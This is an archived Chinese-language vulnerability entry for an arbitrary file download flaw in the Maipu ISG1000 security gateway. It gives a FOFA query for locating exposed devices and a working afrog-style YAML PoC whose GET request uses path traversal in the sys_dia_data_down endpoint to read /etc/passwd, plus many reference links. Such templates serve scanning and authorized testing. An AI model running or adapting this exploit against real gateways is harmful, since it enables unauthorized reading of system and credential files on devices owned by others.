---
title: 'mpsec-isg1000-file-read: 迈普 ISG1000安全网关 sys_dia_data_down 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 迈普ISG1000安全网关
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-mpsec-isg1000-file-read.yaml
biupoc_url: https://poc.biu.life/ti/teebYeDT8EY9mvoUcMwJmkqlJ2wzrZsK3IqF9fhRLrddRKbCI41dRTrT_UQdV-47G8Gzrgx-3IlYBaiOJD9GH-gppf3hdCqllLSnG-XdcUlDQFvVruazIPVW0f-1YsZW6cPlgJ7enZ12LgoVMCCEkwaWjOuCAA
references:
- https://peiqi.wgpsec.org/wiki/iot/%E8%BF%88%E6%99%AE/%E8%BF%88%E6%99%AE%20ISG1000%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20sys_dia_data_down%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/1571.html
- https://blog.csdn.net/m0_57809247/article/details/145186674
- https://github.com/chaitin/xray/blob/master/pocs/mpsec-isg1000-file-read.yml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-43984
- https://scanv.yunaq.com/news/5b5ed74699eed46e11289d69.html
- https://nosec.org/m/share/1713.html
- https://github.com/Kento-Sec/poc/blob/master/%E8%BF%88%E6%99%AE_ISG1000%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3_sys_dia_data_down_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.py
---

# mpsec-isg1000-file-read: 迈普 ISG1000安全网关 sys_dia_data_down 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/teebYeDT8EY9mvoUcMwJmkqlJ2wzrZsK3IqF9fhRLrddRKbCI41dRTrT_UQdV-47G8Gzrgx-3IlYBaiOJD9GH-gppf3hdCqllLSnG-XdcUlDQFvVruazIPVW0f-1YsZW6cPlgJ7enZ12LgoVMCCEkwaWjOuCAA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：迈普ISG1000安全网关
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

迈普 ISG1000安全网关 存在任意文件下载漏洞，攻击者通过漏洞可以获取服务器任意文件fofa: title="迈普通信技术股份有限公司"

## PoC

```yaml
id: mpsec-isg1000-file-read

info:
  name: 迈普 ISG1000安全网关 sys_dia_data_down 任意文件下载漏洞
  author: YekkoY
  severity: high
  description: |-
    迈普 ISG1000安全网关 存在任意文件下载漏洞，攻击者通过漏洞可以获取服务器任意文件
    fofa: title="迈普通信技术股份有限公司"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/%E8%BF%88%E6%99%AE/%E8%BF%88%E6%99%AE%20ISG1000%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20sys_dia_data_down%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
  tags: mpsec,isg1000,file-read
  created: 2023/07/25

rules:
  r0:
    request:
      method: GET
      path: /webui/?g=sys_dia_data_down&file_name=../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_mpsec-isg1000-file-read-迈普-isg1000安全网关-sys-dia-data-down-任意文件下载漏洞.yaml`](../../pocs/2025/2025_mpsec-isg1000-file-read-迈普-isg1000安全网关-sys-dia-data-down-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-mpsec-isg1000-file-read.yaml
- https://peiqi.wgpsec.org/wiki/iot/%E8%BF%88%E6%99%AE/%E8%BF%88%E6%99%AE%20ISG1000%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%20sys_dia_data_down%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/1571.html
- https://blog.csdn.net/m0_57809247/article/details/145186674
- https://github.com/chaitin/xray/blob/master/pocs/mpsec-isg1000-file-read.yml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-43984
- https://scanv.yunaq.com/news/5b5ed74699eed46e11289d69.html
- https://nosec.org/m/share/1713.html
- https://github.com/Kento-Sec/poc/blob/master/%E8%BF%88%E6%99%AE_ISG1000%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3_sys_dia_data_down_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.py
